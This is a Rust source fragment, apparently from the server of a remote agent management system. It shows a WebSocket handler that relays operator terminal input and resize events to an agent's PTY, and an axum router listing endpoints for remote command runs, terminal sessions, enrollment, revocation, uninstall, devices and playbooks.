                                    let rows = value.get("rows").and_then(Value::as_u64).unwrap_or(30) as u16;
                                    state.send_to_agent(&agent_id, &json!({ "type": "pty-resize", "cols": cols, "rows": rows }));
                                }
                                Some("input") => {
                                    if let Some(data) = value.get("data").and_then(Value::as_str) {
                                        let encoded = nyx_protocol::b64_encode(data.as_bytes());
                                        state.send_to_agent(&agent_id, &json!({ "type": "pty-in", "data": encoded }));
                                    }
                                }
                                _ => {}
                            }
                        }
                    }
                    Some(Ok(Message::Ping(payload))) => {
                        let _ = sink.send(Message::Pong(payload)).await;
                    }
                    Some(Ok(Message::Close(_))) | None | Some(Err(_)) => break,
                    _ => {}
                }
            }
        }
    }
    state.unregister_pty_admin(conn_id);
    state.set_pty_agent(conn_id, None);
    crate::attach::leave(&state, &agent_id);
    let _ = sink.send(Message::Close(None)).await;
    tracing::info!(agent = %agent_id, "operator closed the terminal session");
}

pub fn router() -> Router<Arc<AppState>> {
    Router::new()
        .route("/health", get(health))
        .route("/agents", get(agents))
        .route("/agents/{id}/run", post(run_agent))
        .route("/agents/{id}/tags", post(set_tags))
        .route("/agents/{id}/beacon", post(set_beacon))
        .route("/agents/{id}/protocol", post(set_protocol))
        .route("/mesh", get(mesh_view))
        .route("/mesh/{node}/run", post(mesh_run))
        .route("/mesh/{node}/tasks/{task}", get(mesh_task))
        .route("/agents/{id}/pty", get(pty_ws))
        .route("/agents/{id}/reconfigure", post(reconfigure))
        .route("/tasks/{id}", get(task))
        .route("/batch", post(batch))
        .route("/batches/{id}", get(batch_summary))
        .route("/downloads", get(downloads).post(download_start))
        .route("/downloads/{id}", get(download_status))
        .route("/provisioning", get(provisioning))
        .route("/topics", get(topics))
        .route("/topics/{topic}/publish", post(publish_topic))
        .route("/topics/{topic}/messages", get(topic_messages))
        .route("/agents/{id}/subscribe", post(subscribe_agent))
        .route("/agents/{id}/subscriptions", get(agent_subscriptions))
        .route("/enrollments", post(create_enrollment))
        .route("/sessions", get(list_sessions))
        .route("/sessions/{agent}", delete(revoke_session))
        .route("/identities", get(list_identities))
        .route("/agents/{id}/revoke", post(revoke_identity))
        .route("/agents/{id}/uninstall", post(uninstall_agent))
        .route("/agents/{id}/logs", get(agent_logs))
        .route("/devices", get(list_devices).post(add_device))
        .route("/devices/{id}/test", post(test_device))
        .route("/devices/{id}", delete(remove_device))
        .route("/playbooks/run", post(run_playbook))
        .route("/playbooks/runs/{id}", get(playbook_run))
        .route("/playbooks/runs/{id}/stream", get(playbook_stream))
}
